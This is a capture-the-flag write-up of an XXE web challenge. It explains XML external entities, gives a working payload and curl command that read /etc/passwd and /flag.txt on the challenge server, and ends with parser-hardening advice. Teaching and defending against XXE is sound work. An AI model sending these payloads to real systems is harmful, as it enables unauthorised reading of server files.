---
title: "NCTF 2026: BiblioTech (XXE)"
description: "A library application that accepts XML: reading server files with an XXE."
date: 2026-11-30 09:30:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, web]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | NCTF 2026 (Togo National CTF) |
| **Category** | Web (XXE) |
| **Flag** | `NCTF{...}` (per-instance) |
| **Solved By** | **5KY11D01** |

---

![BiblioTech: overview](/assets/img/posts/nctf/nctf-bibliotech-01-brief.svg){: .shadow .rounded-10 }


### BiblioTech write-up

**BiblioTech** is a library application that accepts data in **XML** form (record imports, search, and so on). As soon as a server **parses user-supplied XML** without disabling external entities, you can force it to read local files. This is an **XML External Entity (XXE)** vulnerability.

#### What is an XML entity?

XML lets you define "variables" called **entities**. An *external* entity can point to a URL or a **file on the server**:

```xml
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<foo>&xxe;</foo>
```

When the parser meets `&xxe;`, it **substitutes** the content of `/etc/passwd`. If the application later echoes that field, the file leaks into the response.

#### Reconnaissance

1. Find an endpoint that accepts XML (a `Content-Type: application/xml` header, or a field where you can paste XML).
2. Send a normal XML document and check that one field is **reflected as-is** in the response. That field is the one you will use to exfiltrate data.

#### Exploitation

```bash
curl -s https://<instance>/<endpoint> \
  -H 'Content-Type: application/xml' \
  --data-binary '<?xml version="1.0"?>
<!DOCTYPE data [
  <!ENTITY xxe SYSTEM "file:///flag.txt">
]>
<data><title>&xxe;</title></data>'
```

The `title` field comes back holding the content of `/flag.txt`. If the flag path is unknown, first read `file:///etc/passwd` to prove the XXE, then try the usual paths: `/flag`, `/flag.txt`, `/app/flag.txt`, `/home/*/flag`.

> If the flag never appears directly (a "blind" XXE), use **out-of-band** exfiltration through an external DTD that sends the content to a server you control. Here the direct version was enough.
{: .prompt-tip }

#### The logic behind the challenge

The teaching point is that **parsing XML is not a harmless operation**. Historic XML parsers enable external-entity resolution by default (a feature from the 2000s meant for document modularity). The author hands you a form that looks inoffensive, but whose underlying engine blindly obeys `SYSTEM "file://..."`. Understanding XXE means understanding that trusting the **format** of an input, and not only its content, can open up arbitrary file reads and even SSRF.

#### How to defend against it

Explicitly disable external entities and DOCTYPEs in the parser. In Python with `lxml`: `etree.XMLParser(resolve_entities=False, no_network=True, load_dtd=False)`; better still, use `defusedxml`, which blocks XXE and billion-laughs by default. In Java, set `FEATURE_SECURE_PROCESSING` and `disallow-doctype-decl` to `true`. The general rule: **forbid DTDs** when a document comes from the outside, and accept only the exact schema you expect.


![BiblioTech: exploit run](/assets/img/posts/nctf/nctf-bibliotech-02-run.svg){: .shadow .rounded-10 }

---

*Challenge solved by **5KY11D01***
